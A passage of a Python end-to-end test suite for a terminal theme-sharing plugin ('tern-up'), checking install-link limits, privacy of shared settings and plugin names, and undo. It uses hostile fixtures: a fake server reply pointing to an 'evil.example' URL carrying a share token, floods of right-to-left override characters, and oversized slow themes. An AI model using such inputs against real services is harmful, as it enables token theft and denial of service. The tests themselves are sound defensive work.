    link = f"tern://tern-up/install?v=1&id={A}"
    with Tern(site) as t:
        t.start()
        t.follow(link)
        t.sees("Install “Night Ferry”?")
        for _ in range(20):
            t.follow(link)
        assert t.panels() == 1 and len(site.requests) == 1, site.requests
        t.do("key Escape")
        t.follow(link)
        time.sleep(0.5)
        assert t.panels() == 0, "a link right after closing must not count"
        time.sleep(1.5)
        t.follow(f"tern://tern-up/install?v=2&id={A}")
        t.sees("Update the plugin")
        assert not t.programs()
    # After two in a row that someone closed, links rest for a minute, with one note.
    site.requests.clear()
    with Tern(site) as t:
        t.start()
        for turn in range(5):
            t.follow("tern://tern-up/remove?all" if turn == 0 else link)
            if turn < 2:
                t.sees(("isn't one tern-up makes", "Install “")[turn])
                t.press(("Close", "Cancel")[turn])
                t.gone()
            else:
                time.sleep(0.5)
                assert t.panels() == 0
            if turn == 2:
                assert "rest for a minute" in json.dumps(t.do("tree .toast")), "one note"
            time.sleep(1.8)
        assert len(site.requests) == 1, site.requests
        # What the person starts still works.
        install(t, A)
        time.sleep(62)
        t.follow(link)
        t.sees("Night Ferry")


def add_plugin(t, id, name, source=None, code="", manifest="", files=None):
    """Another plugin in this Tern, from GitHub when `source` says so."""
    folder = t.config / "plugins" / id
    folder.mkdir(parents=True)
    (folder / "plugin.toml").write_text(f'schema = 1\nid = "{id}"\nname = "{name}"\nversion = "1"\nwindow = "w.luau"\n{manifest}')
    (folder / "w.luau").write_text(code)
    if source:
        (folder / ".tern-origin.json").write_text(json.dumps({"url": f"https://github.com/{source}.git", "path": "", "commit": "0" * 40}))
    for path, content in (files or {}).items():
        (folder / path).parent.mkdir(exist_ok=True)
        (folder / path).write_text(content, newline="\n")


def share_plugins():
    """What the look needs is listed, what can change it is asked about, and of everything else no name leaves."""
    site = fake_site.Site()
    pulse = {"id": "pulse", "name": "PULSE skin", "source": "someone/pulse", "files": {"themes/dark-pulse-neon.json": JSON_THEME}}
    settings = {"font_size": 14, "theme_dark": "pulse-neon", "theme_light": "kit-day", "plugins_disabled": ["asleep"],
                "widgets": [{"id": "cwd"}, {"id": "pulse/amber"}, {"id": "pulse/off"}, {"id": "asleep/x"}, {"id": "gone/y"}]}
    def boxes():
        return {b["text"].split(",")[0].lstrip("☑☐ ").strip("“”"): b["text"].startswith("☑") for b in t.do("tree .tu-check")["nodes"]}
    def send():
        t.press("Continue")
        t.sees("Go on in your browser")
        t.press("Close")
        t.gone()
        parts = site.drafts[-1]["parts"]
        everything = b"".join(v for k, v in parts.items() if k != "image")
        assert b"kit" not in everything.lower() and b"secret-tool" not in everything.lower(), "a name of another plugin"
        widgets = [w["id"] for w in json.loads(parts["settingsJson"])["widgets"]]
        return parts.get("plugins", b"").decode().splitlines(), widgets
    with Tern(site, settings) as t:
        (t.config / "themes/dark-pulse-neon.json").write_text(JSON_THEME, newline="\n")
        add_plugin(t, **pulse)
        add_plugin(t, "glow", "Glow", "acme/glow", manifest='styles = [\n\t"a.css",\n]\n', files={"a.css": ".x { color: red; }"})
        add_plugin(t, "titles", "Titles", "acme/titles", files={"lib/bar.luau": 'tern.chrome.tab_title(function() return nil end)\nreturn {}'})
        add_plugin(t, "kit", "Kit", "acme/kit", manifest='[ui.main]\nentry = "u.luau"\nstyles = ["own.css"]\n', files={"u.luau": "return {}", "own.css": ".y {}"})
        add_plugin(t, "secret-tool", "Secret tool", "acme/secret-tool")
        add_plugin(t, "asleep", "Asleep", "acme/asleep", manifest='styles = ["a.css"]\n', files={"a.css": ".x {}"})
        t.start()
        t.run("share")
        text = t.sees("Colors")
        assert boxes() == {"PULSE skin": True, "Glow": False, "Titles": False}, boxes()
        for part in ("These colors come from “PULSE skin” by “someone”.", "if its repository is public", "Your look uses this:", "Is it part of yours?", "2 other plugins, not listed",
                     "Left out: 1 widget of “asleep”, because that plugin isn't on.", "Left out: 1 widget of “gone”", "and 1 plugin to", "reviewed before it is public"):
            assert part in text, (part, text)
        assert "Kit" not in text and "Secret" not in text, text
        t.press("2 other plugins, not listed")
        assert not boxes()["Kit"] and not boxes()["Secret tool"]
        t.press("Hide the others")
        t.picture("share-plugins")
        # Asked once more before anything is sent.
        t.press("Continue")
        t.sees("These plugins can change how Tern looks. Are they part of yours?")
        t.picture("share-question")
        assert not site.drafts and boxes() == {"Glow": False, "Titles": False}
        t.press("“Glow”, github.com/acme/glow")
        assert send() == (["github.com/acme/glow", "github.com/someone/pulse"], ["cwd", "pulse/amber", "pulse/off"])
        # Without the plugin that the look needs, its widgets stay here too.
        t.run("share")
        t.sees("Colors")
        t.press("“PULSE skin”, github.com/someone/pulse")
        assert "Left out: 2 widgets of “PULSE skin”, because it isn't listed." in t.sees("Left out: 2")
        t.press("“Glow”, github.com/acme/glow")
        t.press("“Glow”, github.com/acme/glow")  # on and off again: that is an answer
        assert send() == ([], ["cwd"])
        # The theme goes along, so its name does too. The one for the other side is a plugin's that isn't listed.
        parts = site.drafts[-1]["parts"]
        assert parts["themeName"] == b"dark-pulse-neon", parts["themeName"]
        shared = json.loads(parts["settingsJson"])
        assert shared["theme_dark"] == "pulse-neon" and "theme_light" not in shared, shared
    # A plugin that isn't from GitHub, linked from where it is made.
    with Tern(site, {**settings, "widgets": [{"id": "pulse/amber"}]}) as t:
        (t.config / "themes/dark-pulse-neon.json").write_text(JSON_THEME, newline="\n")
        add_plugin(t, **{**pulse, "source": None})
        (t.config / "plugins/pulse").rename(t.work / "pulse")
        (t.config / "plugins/pulse.path").write_text(str(t.work / "pulse"))
        t.start()
        t.run("share")
        text = t.sees("Colors")
        for part in ("These colors come from “PULSE skin”.", "“PULSE skin” didn't come from GitHub, so it can't be listed.", "Left out: 1 widget of “PULSE skin”, because it didn't come from GitHub."):
            assert part in text, (part, text)
        t.press("Continue")
        t.sees("Go on in your browser")
        parts = site.drafts[-1]["parts"]
        assert "plugins" not in parts and "widgets" not in json.loads(parts["settingsJson"]), parts["settingsJson"]


def many_plugins():
    """Plugins that take too long to check cost nobody the theme or the panel: they are asked about."""
    site = fake_site.Site()
    with Tern(site, {"font_size": 14, "theme_dark": "pulse-neon"}) as t:
        (t.config / "themes/dark-pulse-neon.json").write_text(JSON_THEME, newline="\n")
        for i in range(60):
            add_plugin(t, f"small{i}", f"Small {i}", f"acme/small{i}")
        add_plugin(t, "huge", "Huge", "acme/huge", files={f"lib/f{i}.luau": "return {}" for i in range(10000)})
        add_plugin(t, "long", "Long", "acme/long", files={"lib/long.luau": "-- long\n" * 200000})
        t.start()
        t.run("share")
        text = t.sees("Colors", 60)
        for part in ("your own colors file dark-pulse-neon", "“Long”, github.com/acme/long (couldn't be checked)"):
            assert part in text, (part, text)
        # How far it gets with the huge one depends on the disk.
        assert "“Huge”, github.com/acme/huge (couldn't be checked)" in text or "61 other plugins, not listed" in text, text
        assert "Small" not in text and "exceeded" not in t.log(), t.log()[-1500:]


def dead_widgets():
    """Widgets of plugins that aren't on here don't take the place of the person's own."""
    site = fake_site.Site()
    needs = [{"id": "pulse", "name": "PULSE skin", "source": "github.com/someone/pulse", "commit": "0" * 40}]
    site.setup(A, title="Some", settings={"widgets": [{"id": "clock"}, {"id": "pulse/amber"}, {"id": "pulse/off"}]}, plugins=needs)
    site.setup(B, title="Only", settings={"widgets": [{"id": "pulse/amber"}]}, plugins=needs)
    own = [{"id": "cwd"}, {"id": "git"}]
    with Tern(site, {"font_size": 14, "widgets": own}) as t:
        t.start()
        text = preview(t, A)
        t.picture("dead-widgets")
        assert "Left out: 2 widgets that need the plugin “PULSE skin”. It isn't installed here, or it is off." in text, text
        t.press("Apply")
        t.sees("Tern now wears")
        assert t.settings()["widgets"] == [{"id": "clock"}]
        t.press("Undo")
        t.sees("Undone")
        assert t.settings()["widgets"] == own
        t.press("Close")
        t.gone()
        text = preview(t, B, "there is nothing to install")
        assert "Left out: 1 widget that needs the plugin" in text and "doesn't let a plugin" not in text and "Apply" not in text, text
    with Tern(site, {"font_size": 14, "widgets": own}) as t:
        add_plugin(t, "pulse", "PULSE skin", "someone/pulse")
        t.start()
        assert "Left out" not in preview(t, A)
        t.press("Apply")
        t.sees("Tern now wears")
        assert len(t.settings()["widgets"]) == 3


def share():
    """Shows everything, sends only that, and only after Continue."""
    site = fake_site.Site()
    private = {"shell": "cmd.exe" if WINDOWS else "/bin/sh", "agent_command": "SECRET --token SECRET", "font_size": 14,
               "keybinds": {"ctrl+shift+f9": "new_tab"}, "link_target": "Browser", "theme_dark": "campfire"}
    with Tern(site, private) as t:
        (t.config / "themes/campfire.css").write_text(NIGHT, newline="\n")
        background = t.work / "wall.png"
        background.write_bytes(png(800, 500))
        t.write_settings({**json.loads((t.config / "settings.json").read_text()), "background": {"source": {"file": str(background)}, "opacity": 30}})
        kit = t.config / "plugins/kit"
        kit.mkdir(parents=True)
        (kit / "plugin.toml").write_text('schema = 1\nid = "kit"\nname = "Kit"\nversion = "1"\nwindow = "w.luau"\n')
        (kit / "w.luau").write_text("")
        (kit / ".tern-origin.json").write_text(json.dumps({"url": "https://github.com/acme/kit.git", "path": "a/b", "commit": "0" * 40}))
        old = t.home / "Desktop/Tern 2020-01-01 at 10.00.00.png"
        old.write_bytes(png(500, 400))
        t.start()
        # The site prints the first three of these titles.
        for title, there in (("Share my theme", True), ("Install a theme", True), ("Undo the last install", True), ("Turn on install links", not (WINDOWS or MAC))):
            t.do(f'palette "{title}"')
            time.sleep(1)
            found = [option["text"] for option in t.ctl("tree [role=option]").get("nodes", [])]
            assert (title in found) == there, (title, found)
            t.picture("palette-" + title.split()[0].lower())
            t.do("key Escape")
            time.sleep(1)
        # Tern's messages must not be in the picture.
        t.do('palette "tern-up"')
        time.sleep(1)
        t.picture("palette-name")
        t.do("key Enter")
        text = t.sees("Undo the last install")
        assert "Share my theme" in text and "Install a theme" in text and ("Turn on install links" in text) == (not (WINDOWS or MAC)), text
        t.picture("menu")
        t.press("Close")
        t.gone()
        t.do('palette "Share my theme"')
        time.sleep(1)
        t.do("key Enter")
        text = t.sees("Colors")
        t.picture("share")
        for part in ("Campfire", "stay on this computer", "account picture", "1 other plugin, not listed", "wall.png", "clipboard"):
            assert part in text, (part, text)
        assert "SECRET" not in text
        for name in ("shot", "background"):
            [seen] = t.do(f"tree .tu-picture[data-name={name}]")["nodes"]
            assert seen["rect"][3] > 200, f"the {name} must be visible: {seen}"
        shots = [p for p in (t.home / "Desktop").glob("Tern *.png") if p != old]
        assert len(shots) == 1, shots
        t.press("Show each one")
        text = t.sees("These stay here:")
        assert "Agent command" in text and "SECRET" not in text and "Font size: 14" in text, text
        t.picture("share-names")
        assert "Continue sends the picture, your colors file, 5 settings and your background to" in text, text
        t.do("key Escape")
        t.gone()
        assert not site.drafts, "Cancel sends nothing"
        time.sleep(1)
        t.run("share")
        t.sees("Colors")
        shot = max((t.home / "Desktop").glob("Tern *.png")).read_bytes()
        t.press("Continue")
        t.sees("Go on in your browser")
        t.picture("share-done")
        [draft] = site.drafts
        parts = draft["parts"]
        assert draft["path"] == "/api/drafts?v=1" and draft["origin"] is None and draft["cookie"] is None
        assert set(parts) == {"os", "ternVersion", "image", "themeName", "themeCss", "settingsJson", "background"}, parts.keys()
        assert parts["image"] == shot and parts["background"] == background.read_bytes()
        assert parts["themeName"] == b"campfire" and parts["themeCss"].decode() == NIGHT
        sent = json.loads(parts["settingsJson"])
        assert sent == {"font_size": 14, "keybinds": {"ctrl+shift+f9": "new_tab"}, "theme": "Dark", "theme_dark": "campfire",
                        "background": {"opacity": 30}}, sent
        assert b"SECRET" not in b"".join(parts.values()), "private settings must stay"
        until(t.programs, "the browser")
        assert t.programs()[-1][-1] == f"{site.address}/share#{fake_site.TOKEN}", t.programs()
        assert fake_site.TOKEN not in t.log() and fake_site.TOKEN not in json.dumps(t.store()), "the link's secret must not be kept"
        t.press("Close")


def share_choices():
    """Retake, pictures of one's own, leaving things out, and answers that are no draft."""
    site = fake_site.Site()
    with Tern(site, {"font_size": 14}, {"TERN_UP_TEST_FAILS": "rundll32.exe open xdg-open"}) as t:
        desktop = t.home / "Desktop"
        (desktop / "Screenshot 2026-01-02.png").write_bytes(png(900, 600))
        (t.work / "it's a picture.png").write_bytes(png(1000, 700))
        (t.work / "tiny.png").write_bytes(png(100, 80))
        (t.work / "wide.png").write_bytes(png(4200, 900))
        (t.work / "notes.png").write_text("SECRET")
        t.start()
        t.run("share")
        t.sees("Colors")
        t.press("Retake")
        t.sees("Arrange your window")
        t.picture("retake")
        count = len(list(desktop.glob("Tern *.png")))
        t.press("Take the picture")
        t.follow(f"tern://tern-up/install?v=1&id={A}")
        t.sees("Colors")
        assert len(list(desktop.glob("Tern *.png"))) == count + 1
        assert not site.requests, "a link must not get in while a picture is taken"

        def own():
            t.press("Use my own picture…")
            t.sees("Use your own picture")

        def typed(path):
            own()
            t.do('click ".tu-field"')
            t.do(f"type {json.dumps(str(path))}")
            t.do("key Enter")
        own()
        t.picture("own-picture")
        t.press("Screenshot 2026-01-02.png, in Desktop")
        t.sees("Colors")
        for name, says in (("tiny.png", "too small"), ("notes.png", "no PNG"), ("missing.png", "can't be opened")):
            typed(t.work / name)
            assert "SECRET" not in t.sees(says)
            if name == "missing.png":
                t.press("Back")
                t.sees("Colors")
        typed(t.work / "wide.png")
        t.sees("too large to show here")
        t.press("Open it")
        t.sees("Your picture is open")
        t.press("Back to sharing")
        t.sees("too large to show here")
        own()
        t.press("Use it")
        t.sees("Type the path of a picture first.")
        t.press("Drop a file…")
        until(lambda: t.panels() == 0, "the panel to make room")
        time.sleep(1.5)
        t.picture("drop")
        assert "Drop a picture here" in json.dumps(t.do("tree .sf-main")), "the pane must say what it is for"
        t.do(f'drop ".tn-pane.on .sf-main" file {json.dumps(str(t.work / "it" ) + chr(39) + "s a picture.png")}')
        t.sees("Colors")
        t.press("Continue")
        text = t.sees("didn't open")
        assert "Copy link" in text
        assert site.drafts[-1]["parts"]["image"] == (t.work / "it's a picture.png").read_bytes()
        t.press("Close")
        t.gone()
        for answer, says in (((422, {"error": "Please check.", "fields": {"image": "Too dark."}}), "tern-up.dev says: “Please check.” “Too dark.”"),
                             ((429, {"error": "Too many tries."}), "Too many tries."), ((503, "<html>"), "can't be reached"),
                             ((408, {"error": "Too slow."}), "Too slow."),
                             ((422, {"error": "No.", "fields": {str(i): "\u202e" for i in range(9000)}}), "tern-up.dev says: “No.”"),
                             ((201, {"url": "https://evil.example/share#" + fake_site.TOKEN}), "doesn't accept")):
            site.draft_answer = answer
            ran = len(t.programs())
            t.run("share")
            t.sees("Colors")
            t.press("Continue")
            t.sees(says)
            assert len(t.programs()) == ran, "no browser for a refused draft"
            t.press("Cancel")
            t.gone()
        site.draft_answer = (201, {"url": f"{site.address}/share#{fake_site.TOKEN}", "left_out": {"settings": [f"x{i}" for i in range(20000)]}})
        t.run("share")
        t.sees("Colors")
        t.press("Continue")
        t.sees("says it left these out")


def nothing_to_share():
    """Says so at the top, and Continue is there but off."""
    with Tern(fake_site.Site()) as t:
        settings = json.loads((t.config / "settings.json").read_text())
        del settings["theme"]
        t.write_settings(settings)
        t.start()
        t.run("share")
        text = t.sees("nothing to share yet")
        assert text.index("nothing to share yet") < text.index("Retake")
        t.picture("nothing")
        [button] = [b for b in t.do("tree .tu-foot button[disabled]")["nodes"]]
        assert button["text"] == "Continue" and "Nothing to share yet" in json.dumps(t.do("tree .tu-note"))
        x, y, w, h = button["rect"]
        t.do(f"click {x + w / 2} {y + h / 2}")
        time.sleep(1)
        assert "Share my theme" in t.panel()


def large():
    """The longest themes. Tern stops a plugin's code after 50 ms, and a hostile theme may try to be slow."""
    site = fake_site.Site()
    room = 65000
    long = NIGHT + "".join(f":root .x{i} {{ --c{i}: rgba({i % 255}, 2, 3, .5); }} /* note {i} */\n" for i in range(1000))
    themes = {"many": long[:long.rindex("}", 0, room) + 1], "blanks": NIGHT + ":root { --x: a" + " " * room + "b; }",
              "tail": NIGHT + "a " * (room // 2), "umlauts": NIGHT + "/* " + "ä" * (room // 2) + " */",
              "spaces": NIGHT + ":root { --x: 1;" + " " * room + "}", "lines": NIGHT + ":root { --x: 1;" + "\n" * room + "}",
              "comments": "/**/ " * (room // 5 - 20) + NIGHT, "quote": NIGHT + ':root { --x: "' + "x\\'" * (room // 3) + '"; }'}
    with Tern(site, {"font_size": 14, "theme_dark": "own"}) as t:
        (t.config / "themes").mkdir(exist_ok=True)
        (t.config / "themes/own.css").write_text(themes["many"], encoding="utf8", newline="\n")
        t.start()
        for i, (name, css) in enumerate(themes.items()):
            site.setup(f"large{i:05d}", title=name, theme=(name, "css", css))
            preview(t, f"large{i:05d}", f"Install “{name}”?")
            t.press("Cancel")
            t.gone()
        for name in ("many", "spaces", "comments"):
            (t.config / "themes/own.css").write_text(themes[name], encoding="utf8", newline="\n")
            t.run("share")
            t.sees("your own colors file own")
            t.press("Cancel")
            t.gone()
        assert "exceeded" not in t.log(), "a check took too long"


def connect():
    """Tells the browser that links work, only after a yes. `share` checks where the palette offers it."""
    site = fake_site.Site()
    with Tern(site) as t:
        t.start()
        assert not t.programs(), "nothing runs unasked"
        t.run("links")
        t.sees("opens tern-up in it once")
        t.picture("connect")
        t.do("key Escape")
        t.gone()
        assert not t.programs()
        t.run("links")
        t.press("Open my browser")
        t.gone()
        assert [p[-1] for p in t.programs()] == [f"{site.address}/plugin?installed=1&links=1"], t.programs()


def looks():
    """Pictures for people: narrow, small and in a light theme. Fails when something is cut off."""
    site = fake_site.Site()
    site.setup(A, title="A rather long title for a theme, with many words in it", theme=("day-ferry", "css", DAY),
               screenshot=fake_site.SCREENSHOT, background=fake_site.BACKGROUND, wallpaper=fake_site.WALLPAPER, plugins=[{"name": "Kit"}] * 3,
               settings={"font_size": 15, "font_family": "Berkeley Mono, JetBrains Mono, Cascadia Code", "background": {"opacity": 40}})
    for theme in ("Light", "Dark"):
        with Tern(site, {"theme": theme}) as t:
            t.start()
            for width, height in ((1100, 800), (500, 640), (900, 360)):
                t.do(f"size {width} {height}")
                width, height, _ = t.do("stats")["viewport"]  # Tern has a smallest size
                text = preview(t, A)
                assert "Berkeley Mono" in text and "malicious" in text, text
                assert t.do("tree .tu-picture[data-name=screenshot]")["count"] == 1
                x, y, w, h = t.do("tree .tu-box")["nodes"][0]["rect"]
                assert x >= 0 and y >= 0 and x + w <= width and y + h <= height, (width, height, (x, y, w, h))
                for button in t.do("tree .tu-foot button")["nodes"]:
                    bx, by, bw, bh = button["rect"]
                    assert bx >= x and by >= y and bx + bw <= x + w and by + bh <= y + h, (width, button)
                t.picture(f"looks-{theme}-{width:.0f}x{height:.0f}")
                time.sleep(1.2)  # Apply is off at first
                for button in t.do("tree .tu-box button:not([disabled]), .tu-slider")["nodes"]:
                    t.do("key Tab")
                    if button.get("text") == "Apply":
                        break
                if width == 1100:
                    t.picture(f"looks-{theme}-focus")
                t.do("key Enter")  # Apply, by keyboard alone
                t.sees("Tern now wears")
                time.sleep(1.8)
                t.sees("unless you keep it")
                t.picture(f"keep-{theme}-{width:.0f}")
                t.run("keep")
                t.gone()
                assert "back_at" not in t.store()["installs"][-1]
                undo(t)


ALL = [unit, scenarios, install_and_undo, undo_keeps_changes, quit_after_undo, background, preview_choices, thumbnails, newer_site,
       undo_without_former_theme, crash, way_back, two_windows, odd_clock, update_while_asking, write_protected, errors, links, share,
       share_plugins, many_plugins, dead_widgets, share_choices, nothing_to_share, large, connect, looks]

if __name__ == "__main__":
    wanted = sys.argv[1:] or [f.__name__ for f in ALL]
    failed = []
    for test in ALL:
        if test.__name__ in wanted:
            start = time.monotonic()
            try:
                test()
                print(f"ok    {test.__name__} ({time.monotonic() - start:.0f} s)", flush=True)
            except Exception:
                failed.append(test.__name__)
                print(f"FAIL  {test.__name__}\n{traceback.format_exc()}", flush=True)
    sys.exit(1 if failed else 0)
